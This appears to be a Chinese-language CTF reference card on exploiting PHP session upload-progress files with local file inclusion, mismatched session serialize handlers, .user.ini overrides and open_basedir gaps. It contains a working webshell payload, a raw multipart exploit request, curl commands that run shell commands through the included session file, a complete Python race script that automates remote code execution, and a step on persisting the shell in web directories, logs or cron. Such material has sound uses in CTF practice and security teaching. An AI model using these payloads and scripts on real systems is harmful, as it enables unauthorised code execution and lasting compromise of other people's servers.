---
title: "CTF Web - PHP Session 与上传进度利用"
categories: ["web"]
topics:
  - "session.upload_progress 写入机制与文件格式"
  - "session 文件路径、命名与 GC 落地窗口"
  - "serialize_handler 差异与会话反序列化"
  - "LFI 包含会话文件拿 shell"
  - "open_basedir / upload_tmp_dir 交互"
signals:
  - "phpinfo 中 `session.upload_progress.enabled` 为 On，`session.upload_progress.name` 为 PHP_SESSION_UPLOAD_PROGRESS"
  - "报错 `Warning: session_start(): open(/var/lib/php/sessions/sess_xxx, O_RDWR) failed` 泄露 save_path"
  - "LFI 参数能读到 `/tmp/sess_<id>` 且内容以 `upload_progress_` 开头"
  - "响应 `Set-Cookie: PHPSESSID=...` 且未设置 HttpOnly/Secure"
  - "`session.save_path` 为 `/tmp` 或 `/var/lib/php/sessions`，目录里可见 `sess_*`"
  - "上传接口响应里出现 `start_time`、`bytes_processed`、`files` 三个键"
  - "可写 `.user.ini`，且 `session.upload_progress.cleanup` 可被覆盖为 0"
  - "错误页出现 `session.serialize_handler`、`session_decode()` 或 `Failed to decode session object` 警告"
load_when: "目标存在文件包含且 PHP 版本 5.4+，或需要判断 session 文件能否被自动写入、如何与 LFI 组合、serialize_handler 是否可做对象注入时加载本文"
---

# CTF Web - PHP Session 与上传进度利用

> **适用版本**：PHP 5.4–8.3（upload_progress 自 5.4 引入）；session 文件格式与句柄解析规则在该区间基本稳定，差异点在 serialize_handler 与 sid 字符集
> **最后更新**：2026-12-13
> **覆盖**：upload_progress 自动写会话文件、save_path 与 GC 窗口、serialize_handler 错位导致的会话反序列化、LFI 包含会话文件、open_basedir 与 upload_tmp_dir 的边界
> **参考**：PHP 手册 Session 扩展、session.upload_progress、session_decode、PHP 源码 rfc1867.c、phpggc

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **判据 1**：`phpinfo()` 或 `.user.ini` 中 `session.upload_progress.enabled = On`（5.4+ 默认）→ 说明只要存在一个文件上传表单，即使页面从不调用 `session_start()`，也能让 PHP 自动写出 `sess_<sid>` 文件。
- **判据 2**：报错出现 `session_start(): open(/var/lib/php/sessions/sess_xxx, O_RDWR) failed` → 直接给出 `save_path` 与文件命名规则，省掉猜路径的一步。
- **判据 3**：文件包含点（`?file=`、`?page=`、`?tpl=`）能读到 `/tmp/sess_<id>` 且内容以 `upload_progress_` 开头 → upload_progress + LFI 的组合成立，接下来只解决"何时读"的时序问题。
- **判据 4**：响应 `Set-Cookie: PHPSESSID=` 且没有 `HttpOnly`/`Secure` → 会话 ID 完全由客户端决定，`session.use_strict_mode=0`（默认）会接受任意合法字符的 ID，文件名可控。
- **判据 5**：`session.save_path` 指向 `/var/lib/php/sessions` 且目录权限为 `1733` → 可写不可列，只能按已知文件名读，无法靠目录遍历枚举别人的会话。
- **判据 6**：`/tmp` 是 `1777` 且能看到 `sess_*` → 既可直接按名读，也可用目录列举发现他人的会话文件，适合做固定 ID 之外的旁路。
- **判据 7**：`session.upload_progress.cleanup = On`（默认）→ 进度数据在请求结束即被清掉，必须并发：一个连接慢速上传挂着，另一个连接同时包含文件。
- **判据 8**：`session.serialize_handler = php_serialize` → 会话文件是整体 `a:1:{...}`，与 `php` 的 `key|value` 不兼容，两处处理器不一致时就是对象注入点。
- **判据 9**：`open_basedir` 非空且不含 `/tmp` → include 会被拦，但 PHP 内部写 session 不受该限制，需要把 `save_path` 挪到白名单内目录。
- **判据 10**：`enable_post_data_reading = Off` 或 `file_uploads = Off` → PHP 不解析 multipart body，upload_progress 不会触发，整条链退化为普通 LFI。

看到上述信号后的分支决策：

- 有 LFI + 有上传点 → 先验证 upload_progress 能落文件，再解决时序，最后换 payload 拿 shell。
- 有 LFI 无上传点 → 找其它写会话的入口：登录、购物车、验证码计数、`session.auto_start=1` 的任意页面。
- 无 LFI → 找读会话的其它出口：SQL 注入 `LOAD_FILE`、`/tmp` 目录列表、`phpinfo` 泄露、备份文件、SSRF 的 `file://`。
- `cleanup=On` 且窗口太短 → 三选一：慢速大文件拉长 body 读取、`.user.ini` 写 `cleanup=0`、或让应用显式 `session_write_close()` 后再做 include。
- `serialize_handler` 两处不一致 → 构造 `|` 注入让 `unserialize` 吃攻击者给的 `O:` 串，再找 POP 链。
- `open_basedir` 限制 → 用 `.user.ini` 把 `session.save_path` 改到可包含目录，或改用 `upload_tmp_dir` 下的临时文件。

按序补测，命中即止：

1. 取 `phpinfo()` 或报错，确认 `enabled`、`name`、`cleanup`、`save_path` 四个值。
2. 发一个带 `PHP_SESSION_UPLOAD_PROGRESS` 字段的 multipart 请求，`Cookie: PHPSESSID=probe123`。
3. 立刻用 LFI 读 `/tmp/sess_probe123`，确认内容含 `upload_progress_` 前缀。
4. 若读到空内容 → 判断是 cleanup 时机还是路径错误，改慢速并发再试。
5. 换成 `<?php ...?>` 的 payload，并发包含并访问 `?c=id` 验证执行。

## 核心知识点

### 1. upload_progress 的写入条件与文件格式

- 默认配置：`session.upload_progress.enabled=On`、`name=PHP_SESSION_UPLOAD_PROGRESS`、`prefix=upload_progress_`、`freq=1%`、`min_freq=1`、`cleanup=On`，均在 PHP 5.4 引入。
- 触发四要素：`POST` + `multipart/form-data` + 含名为 `session.upload_progress.name` 的字段 + `file_uploads=On` 且 `enable_post_data_reading=On`。
- 请求必须带 `Cookie: PHPSESSID=<可控 id>`；不带的话 PHP 会新建一个随机 id，文件名不可知。
- **不需要**应用调用 `session_start()`：PHP 在解析 body 时就会初始化会话并写入进度，这正是它成为通用写文件原语的原因。
- 进度条目键名是 `prefix + 字段值`，字段值原样拼接，不做转义，所以 `<?php ...?>` 会完整落在键名里、位于 `|` 之前。
- 会话文件形态（Linux、`save_path=/tmp`）：`/tmp/sess_<sid>`，内容前缀固定 `upload_progress_`。
- PHP 在每次进度更新时把会话刷盘（否则进度条无法被另一个请求读到），所以文件在 body 还在读的时候就已经存在。
- 请求结束时若 `cleanup=On`，PHP 会 `unset` 该进度条目并按剩余 `$_SESSION` 重写文件，通常变成 `upload_progress_|a:0:{}` 或空文件。
- 字段值里出现 `|` 会在 `php` 处理器下截断键名，payload 必须避开竖线。
- 同一个请求里发多个同名字段时以最后一个为准，可用来做覆盖写入。

```http
POST /index.php?f=/tmp/sess_ctf123 HTTP/1.1
Host: target
Cookie: PHPSESSID=ctf123
Content-Type: multipart/form-data; boundary=----poc

------poc
Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"

<?php system($_GET['c']);?>
------poc
Content-Disposition: form-data; name="f"; filename="a.bin"
Content-Type: application/octet-stream

AAAA...（大块数据，慢速发送以拉长窗口）
------poc--
```

### 2. 会话文件路径、命名与落地窗口

- `session.save_path` 的默认值取决于构建方式：源码编译是 `/tmp`，Debian/Ubuntu 打包版是 `/var/lib/php/sessions`，部分镜像仍是 `/var/lib/php5`。
- 支持 `N;MODE;/path` 语法（例如 `5;0640;/var/lib/php/sessions`），`N` 表示按哈希分几级子目录，此时路径要为 `sess_` 文件补上同样的分级。
- 文件名固定 `sess_` + sid；PHP 7.1+ 对用户提供的 sid 只接受 `[a-zA-Z0-9,-]`，因此**不能**再用 `../` 做路径穿越，旧版本才有这类空间。
- 默认 `session.sid_length=26`、`session.sid_bits_per_character=5`，自造 id 时用短串即可，不必凑长度。
- 目录权限常见 `1733`（`drwx-wx-wt`）：可创建、可写、不可读，意味着只能按已知文件名包含，不能枚举。
- `/tmp` 是 `1777`，可列出，适合在不知道 sid 时找别人的会话文件，也适合观察自己的文件何时出现/消失。
- 生命周期由 `session.gc_maxlifetime`（默认 1440 秒）与 `gc_probability/gc_divisor`（默认 1/100）决定；Debian 把 probability 设为 0 并交给 cron，所以"存活多久"要看发行版。
- 相对 GC，`cleanup=On` 才是真正的短窗口：它在上传完成时立刻清空进度条目，窗口等于 body 读取时间。
- 应用显式调用 `session_write_close()` 后脚本仍可继续执行，此时文件已落盘而请求未结束，是"同请求内包含"的唯一机会。
- `upload_tmp_dir` 里的临时文件名为 `php` + 6 位随机字符（如 `/tmp/phpA1b2C3`），无法预测，只能竞态扫描目录或靠报错泄露。

### 3. serialize_handler 差异与会话反序列化

| handler | 文件形态 | 解析规则 | 典型风险 |
| --- | --- | --- | --- |
| `php` | `key\|serialize(value)` 逐变量拼接 | 以第一个 `\|` 切分键与值 | 键名可注入，值内 `\|` 会错位 |
| `php_binary` | `chr(len).key.serialize(value)` | 先读长度字节再读键 | 长度错位导致整体解析失败 |
| `php_serialize` | 整体的 `a:N:{...}` | 一次性 `unserialize` | 与 `php` 混用即产生对象注入 |
| `wddx` | XML 文档 | PHP 7.4 起移除 | 只在老环境需要考虑 |

- 默认 `session.serialize_handler=php`，其格式是 `name|serialized_value`，多个变量重复该模式。
- `php_serialize` 把整个 `$_SESSION` 序列化成一个数组，`session_decode()` 会一次性重建，不做逐段切分。
- 危险组合：**写端 `php_serialize`、读端 `php`**。写出来的文件里键名带着攻击者的值，其中若含 `|`，`php` 处理器会把它当分隔符，`|` 之后的内容被当成序列化值交给 `unserialize()`。
- `unserialize()` 容忍尾随垃圾：解析出一个完整对象后，剩下的 `";a:5:{...}}` 被忽略，所以不必构造完美的闭合。
- 反向组合（写端 `php`、读端 `php_serialize`）一般只会得到 `Failed to decode session object. Session has been destroyed`，因为整串不是合法数组，价值较低。
- 触发对象注入还要求目标有可用的魔术方法链（`__wakeup`/`__destruct`/`__toString`），phpggc 可直接按框架生成。
- `session_decode()` 失败时返回 `false` 并保留已有 `$_SESSION`，可用来做"部分覆盖"，把可控字段塞进已存在的会话。
- 处理器差异在真实环境里很常见：同一 `save_path` 被两个 vhost 共享，而两个应用的 `ini_set('session.serialize_handler', ...)` 不同。

```
# 写端 php_serialize 落盘的近似形态（长度 N 由 PHP 自己写入，攻击者不用计算）
a:1:{s:N:"upload_progress_|O:8:"stdClass":1:{s:1:"a";s:1:"b";}";a:5:{...}}
# 读端切到 php 处理器后，按 | 切分，交给 unserialize() 的实际是：
O:8:"stdClass":1:{s:1:"a";s:1:"b";}";a:5:{...}}
# 尾随垃圾被忽略，对象被成功创建
```

### 4. LFI 组合：包含会话文件拿 shell

- 包含点必须能带出完整文件名 `sess_<sid>`；先确认 LFI 是否追加 `.php` 后缀，追加了就不能直接包含无后缀的会话文件。
- 后缀补全的经典绕法：`%00` 截断（PHP < 5.3.4）、超长路径截断（PHP < 5.3.0）、或改用 `php://filter` 一类的伪协议。
- 内容以 `upload_progress_` 开头不影响执行：include 只要在文件里遇到 `<?php` 就会切换到 PHP 模式，前缀只是普通输出。
- payload 用 `<?php system($_GET['c']);?>`，避免 `|`、避免依赖 `short_open_tag`；要更短可用 `<?=\`id\`?>` 但需要短标签开启。
- 若 `<?php` 被过滤，可换 `<?=`；若 `<?` 也被过滤，考虑 base64 + `php://filter/convert.base64-decode` 组合。
- 时序是核心：请求 A 用真实 `Content-Length` 慢速发送大 body，请求 B 在 A 进行中循环 include，B 命中后立刻带 `?c=id` 验证。
- `Content-Length` 必须准确：PHP 的 rfc1867 解析依赖它，`Transfer-Encoding: chunked` 的请求不会产生进度数据。
- 慢速不要低于 `freq` 的刷新粒度；默认 `1%` 配大文件已经足够，若设了 `freq=100%` 则整个上传期间只有一次写入。
- 包含成功但执行无输出，多半是 `disable_functions` 拦了 `system`，改 `file_get_contents('/flag')` 或 `print_r(scandir('/'))`。
- 若目标有 OPcache/文件缓存，包含到旧内容时等一两秒再试，或换一个 sid 重新走一遍。

### 5. 没有文件包含时的读取路线

- 目录可列（`/tmp` 为 `1777`）时，可用同一个 LFI 之外的读原语（SQL 注入的 `LOAD_FILE`、SSRF 的 `file://`）直接读 `sess_*`。
- SQL 注入 + `LOAD_FILE('/tmp/sess_xxx')` 需要 `FILE` 权限，且结果受 `max_allowed_packet` 与二进制截断影响。
- 应用若把 `$_SESSION` 内容写进日志、数据库或响应体，可用它反查自己写入的进度键名，确认"写进去了"。
- `session_id()` 的入参若来自请求（例如 `session_id($_GET['sid'])`），可让 PHP 去读任意 `sess_*` 文件，等于给了一个按名读文件的入口。
- `session.auto_start=1` 时任何请求都会创建会话文件，但内容不可控，只能用于确认路径与权限。
- `phpinfo()` 页面会打印 `session.save_path` 与 `session.upload_progress.*`，即使不能包含文件，也能为下一步（比如写 `.user.ini`）提供依据。
- 备份/源码泄露里常能看到 `session_start()` 的调用点与自定义 handler，据此判断是否存在第二处会话解析。
- `save_path` 落在容器挂载的持久卷时，会话文件可跨重启保留，适合把 payload 留在里面做持久化入口，而不是一次性包含。

### 6. 与 upload_tmp_dir、open_basedir、GC 的交互

- `open_basedir` 限制的是 PHP 用户态的文件函数（`include`、`file_get_contents`），`/tmp` 不在白名单时包含直接失败并告警。
- 大量实测表明 PHP 内部写会话文件不走 `open_basedir` 检查（历史上多次被用作绕过手法），但"写得进"不等于"读得出"，读仍受白名单约束。
- 若目标目录白名单包含 `/var/www/html`，可用 `.user.ini` 把 `session.save_path` 改到该目录下，从而让会话文件落在可包含范围。
- `session.save_path` 是 `PHP_INI_ALL`，`.user.ini` 可以覆盖；`session.upload_progress.cleanup` 是 `PHP_INI_PERDIR`，同样可覆盖。
- `.user.ini` 只对同目录及子目录的 PHP 生效，且需要目标目录可写、`user_ini.filename` 未被关闭。
- `upload_tmp_dir` 与 `save_path` 同目录时，`phpXXXXXX` 临时文件会和 `sess_*` 混在一起；临时文件在请求结束时删除，窗口比会话文件更短。
- `sys_temp_dir` 或环境变量 `TMPDIR` 会影响未显式配置时的默认 `save_path`，容器里常见 `/tmp` 被挂成 tmpfs，重启即失。
- `session.gc_maxlifetime` 小于上传耗时会话可能在上传途中被回收，长窗口场景要顺手确认这个值。

## 攻击链与解题流程

### Step 1 确认写会话的三个前提

**目的**：确认 `upload_progress` 开启、`save_path` 已知、包含点存在，排除"根本写不进去"。
**命令**：`curl -s 'http://t/phpinfo.php' | grep -E 'upload_progress|save_path|serialize_handler'; curl -s 'http://t/?f=/etc/passwd' | head -3`
**失败分支**：`enabled=Off` 或 `enable_post_data_reading=Off` → 放弃 upload_progress，改找登录/购物车等写会话的业务；包含点不存在 → 转 `php://filter`、日志包含或其它读文件原语。

### Step 2 让会话文件落地

**目的**：用最小代价确认 `sess_<sid>` 被创建且内容含 payload。
**命令**：`curl -s -F 'PHP_SESSION_UPLOAD_PROGRESS=<?php echo 1;?>' -F 'f=@big.bin' -b 'PHPSESSID=probe123' 'http://t/upload.php' &` 随后 `curl -s 'http://t/?f=/tmp/sess_probe123'`
**失败分支**：读到空或 `upload_progress_|a:0:{}` → cleanup 已触发，改慢速大文件；404 → 路径或 sid 不对，回 Step 1 核对 `save_path` 与是否带 Cookie。

### Step 3 拉长窗口并并发包含

**目的**：在上传进行中稳定命中含 payload 的会话文件。
**命令**：`python3 race.py`（见工具节，慢速 socket 上传 + 多线程 LFI）
**失败分支**：始终读不到 → 检查 `Content-Length` 是否真实、是否被反代缓冲；命中但内容被截断 → 减小单次发送块或调大 `freq` 粒度。

### Step 4 换取命令执行

**目的**：把 `<?php echo 1;?>` 换成 webshell，验证 RCE。
**命令**：`curl -s 'http://t/?f=/tmp/sess_probe123&c=id'`，payload 为 `<?php system($_GET['c']);?>`
**失败分支**：无输出 → 试 `disable_functions`（换 `scandir`/`file_get_contents`）；包含到旧内容 → 换新 sid 重来；有 WAF 拦 `<?php` → 换 `<?=` 或 base64 伪协议。

### Step 5 清理与持久化

**目的**：避免会话被 GC 或覆盖，留下稳定入口并记录证据。
**命令**：`curl -s 'http://t/?f=/tmp/sess_probe123&c=cp /tmp/sess_probe123 /tmp/x.php'`，或直接把 payload 写进 web 目录
**失败分支**：`/tmp` 与 web 目录不同挂载 → 改用 `general_log`/日志文件；目标重启会清 `/tmp` → 把马写到应用可写目录，或落到数据库/计划任务。

## 常见变体与绕过

- **`.user.ini` 关掉 cleanup**：写入 `session.upload_progress.cleanup=0` 后进度数据长期保留；判据是上传结束一分钟后仍能读到 `upload_progress_` 前缀。
- **慢速大文件拉窗口**：真实 `Content-Length` + 每次 4KB 的节奏把 body 读取拖到几十秒；判据是并发 LFI 连续多次命中而非偶发。
- **`php_binary` 处理器**：文件以长度字节开头，`|` 不再是分隔符；判据是内容首字节为不可见控制字符而非 `u`。
- **`php_serialize` 写 + `php` 读**：值里的 `|` 让后半段被 `unserialize`；判据是响应出现 `__wakeup` 触发的副作用（文件创建、请求外发）。
- **自选 session id**：`use_strict_mode=0` 时任意 `[a-zA-Z0-9,-]` 串都被接受；判据是服务端返回的 `Set-Cookie` 与你送的值一致。
- **`save_path` 分级目录**：`N;/path` 配置下文件在哈希子目录里；判据是 `/tmp/sess_x` 404 而 `/tmp/1/2/sess_x` 命中。
- **短标签 payload**：`<?=\`id\`?>` 依赖 `short_open_tag=On`；判据是 `phpinfo` 里该值为 On 且 `<?=` 生效。
- **会话文件当上传点**：即使没有文件上传表单，只要应用接受 `multipart/form-data` 且带该字段就能触发；判据是响应 200 且文件出现。
- **日志 + 会话双写**：把 payload 同时写进 `access.log` 与会话文件，哪个能包含用哪个；判据是两处都能读到同一段 `<?php`。
- **`session.upload_progress.name` 被改**：字段名不是默认值时，用默认名不会触发；判据是发默认名后文件不出现、换自定义名后出现。

## 工具与脚本模板

1. `curl -F 'PHP_SESSION_UPLOAD_PROGRESS=<?php ...?>' -F 'f=@big.bin' -b 'PHPSESSID=x'` — 最小触发命令，`-F` 自动构造 multipart。
2. `curl --limit-rate 1k -F ...` — 用限速把上传拖长，比手写 socket 简单，但要注意总时长。
3. `php -r 'echo ini_get("session.save_path"), PHP_EOL;'` — 在本地镜像里确认默认路径，便于对照目标。
4. `python3 -c 'import requests; print(requests.get("http://t/?f=/tmp/sess_x").text)'` — 快速验证 LFI 是否读到会话文件。
5. `ffuf -u 'http://t/?f=/tmp/FUZZ' -w sids.txt` — 已有 sid 列表时批量探测（通常配合目录列举）。
6. `Burp Suite Repeater` — 手工调 multipart 边界与字段名，观察 `Set-Cookie` 与响应差异。
7. `Turbo Intruder` — 用 `engine=HTTP2` + 慢速 body 做并发包含，比多线程 requests 稳定。
8. `phpggc` — `phpggc Laravel/RCE1 system id -b` 生成 POP 链，用于 serialize_handler 错位的对象注入。
9. `sqlmap --file-read=/tmp/sess_x` — 有 SQL 注入且 `FILE` 权限时直接读会话文件。
10. `docker run --rm -p8080:80 -v $PWD:/var/www/html php:7.4-apache` — 本地复现 upload_progress 行为与 cleanup 时机。
11. `nc -lvvp 8000` — 做带外监听，观察会话反序列化后是否有回连。
12. `curl -s 'http://t/?f=php://filter/convert.base64-decode/resource=/tmp/sess_x'` — 需要剥离前缀/绕过滤时的伪协议入口。

```python
#!/usr/bin/env python3
# 依赖：仅标准库。用途：慢速 multipart 维持会话文件，同时并发 LFI 触发执行
import socket, threading, time, http.client

HOST, PORT, PATH = "127.0.0.1", 8080, "/upload.php"
SID = "ctf123456"
PAY = b"<?php system($_GET['c']);?>"
B = b"----poc"
HEAD = (b"--" + B + b"\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\n"
        + PAY + b"\r\n--" + B + b"\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.bin\"\r\n"
        b"Content-Type: application/octet-stream\r\n\r\n")
TAIL = b"\r\n--" + B + b"--\r\n"
TOTAL = len(HEAD) + 4096 * 300 + len(TAIL)

def slow_post():
    s = socket.create_connection((HOST, PORT))
    req = (f"POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\nCookie: PHPSESSID={SID}\r\n"
           f"Content-Type: multipart/form-data; boundary={B.decode()}\r\n"
           f"Content-Length: {TOTAL}\r\nConnection: close\r\n\r\n").encode()
    s.sendall(req + HEAD)
    for _ in range(300):                 # 拉长到约 15 秒，覆盖 concurrent include 的窗口
        s.sendall(b"A" * 4096)
        time.sleep(0.05)
    s.sendall(TAIL)
    s.close()

def hit(i):
    c = http.client.HTTPConnection(HOST, PORT, timeout=5)
    c.request("GET", f"/?f=/tmp/sess_{SID}&c=id")
    body = c.getresponse().read()
    c.close()
    if b"uid=" in body:
        print("[+] shell:", body.decode(errors="ignore").strip())
        return True
    return False

threading.Thread(target=slow_post, daemon=True).start()
for i in range(200):
    if hit(i):
        break
    time.sleep(0.1)
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 上传后会话文件为空或只剩 `upload_progress_` | `cleanup=On` 且请求已结束 | 慢速上传保持连接，或 `.user.ini` 写 `cleanup=0` |
| 包含返回 200 但内容为空 | 文件名/路径错，或 sid 与实际 Cookie 不一致 | 用 `phpinfo` 的 `save_path` 复核，确认 Cookie 原样回传 |
| 包含报 `failed to open stream: No such file` | LFI 追加了 `.php` 后缀或路径被拼接 | 用 `%00`（老版本）、路径截断，或换伪协议 |
| 上传请求不带 Cookie | 服务端新建随机 sid，文件名不可知 | 显式加 `Cookie: PHPSESSID=<自定义>` |
| payload 含 `|` 后只写入前半段 | `php` 处理器按 `|` 切分键值 | 换掉 payload 中的竖线，或改用 `php_serialize` |
| 慢速上传没触发进度 | 用了 chunked 传输，PHP 拿不到 `Content-Length` | 用原始 socket 写死 `Content-Length` |
| `open_basedir` 告警且 include 失败 | 会话路径不在白名单 | `.user.ini` 改 `session.save_path` 到白名单目录 |
| 包含成功但 `system` 无输出 | `disable_functions` 拦截 | 换 `scandir`/`file_get_contents`/`include` 读 flag |
| 会话文件几分钟后消失 | `gc_maxlifetime` 到期或 `/tmp` 被清 | 换长生命周期路径，或把马搬出 `/tmp` |

验证：

- 验证：用 LFI 读到 `upload_progress_<?php ...?>` 的完整字节，才算"写进去"；只看上传 200 不算。
- 验证：并发命中至少两次且响应含命令输出，才算时序稳定；偶发一次可能是缓存。
- 验证：`phpinfo` 里 `session.upload_progress.name` 与发送字段名逐字一致，才能排除"字段名不对"。
- 验证：`.user.ini` 生效需在目标目录放一个 PHP 文件并确认 `cleanup` 变为 0（`phpinfo` 或行为差异）。
- 验证：对象注入必须以魔术方法副作用为证据（文件落地、外连、日志异常），仅"反序列化未报错"不算。

## 进阶方向

1. 在 PHP 7.4/8.0/8.2 三个版本上重复同一 LFI + upload_progress 流程，记录 `cleanup` 时机与文件刷盘频率的差异。
2. 读 PHP 源码 `main/rfc1867.c` 的 `php_session_rfc1867_callback`，确认进度刷新由谁触发、`Content-Length` 缺失时行为如何。
3. 构造最小复现：两个 vhost 共享 `save_path`，分别用 `php`/`php_serialize`，验证 `|` 错位能否稳定产出对象注入。
4. 测试 `.user.ini` 对 `session.save_path`、`session.upload_progress.cleanup`、`session.serialize_handler` 的实际可覆盖性（不同 SAPI 结果可能不同）。
5. 研究 `open_basedir` 下 `session.save_path` 的写入是否真的绕过限制，给出可复现的最小用例与版本矩阵。
6. 组合 `session.upload_progress` 与 OPcache：包含到旧字节码时是否仍执行旧内容，验证缓存键与 `opcache.validate_timestamps` 的关系。
7. 容器场景：`/tmp` 为 tmpfs 时重启即失，评估把会话文件落到持久卷或数据库 session handler 的可行性。

## 参考来源

- PHP 手册：Session Upload Progress，https://www.php.net/manual/en/session.upload-progress.php （访问于 2026-12-13）
- PHP 手册：Session 配置项（session.save_path、serialize_handler、gc_*），https://www.php.net/manual/en/session.configuration.php （访问于 2026-12-13）
- PHP 手册：session_decode，https://www.php.net/manual/en/function.session-decode.php （访问于 2026-12-13）
- PHP 手册：session_start，https://www.php.net/manual/en/function.session-start.php （访问于 2026-12-13）
- PHP 手册：Session 安全（session.security.ini），https://www.php.net/manual/en/session.security.ini.php （访问于 2026-12-13）
- PHP 手册：open_basedir 配置，https://www.php.net/manual/en/ini.core.php#ini.open-basedir （访问于 2026-12-13）
- OWASP：Session Fixation，https://owasp.org/www-community/attacks/Session_fixation （访问于 2026-12-13）
- phpggc：PHP 反序列化利用链生成器，https://github.com/ambionics/phpggc （访问于 2026-12-13）
